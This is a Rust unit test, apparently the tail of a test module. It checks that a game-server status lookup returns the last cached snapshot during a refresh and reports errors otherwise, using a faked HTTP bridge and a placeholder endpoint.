    fn status_during_a_refresh_uses_the_last_snapshot_without_waiting() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://refreshing.example", "admin").unwrap();
        let fail = std::rc::Rc::new(std::cell::Cell::new(false));
        let failing = fail.clone();
        let _fake = bridge::fake::install(move |request| {
            assert_eq!(request["method"], "http");
            if failing.get() {
                Err("timed out".into())
            } else {
                Ok(json!({"games":[{
                    "id":"cached","name":"Cached Game","type":"factorio",
                    "disabled":false,"approvedDevices":0,"state":"running","detail":"","serverFingerprint":null
                }],"refreshedAt":""}))
            }
        });
        let cached = status(&saved).unwrap();
        assert_eq!(cached["games"][0]["legacyAgent"], false);
        fail.set(true);
        assert!(status(&saved).is_err());
        {
            let _busy = Refreshing::begin(&saved.endpoint);
            assert_eq!(status(&saved).unwrap(), cached);
        }
        assert!(status(&saved).is_err());
        assert!(refresh(&saved).is_err());
        assert_eq!(endpoints()[&saved.endpoint].refreshing, 0);
    }
}
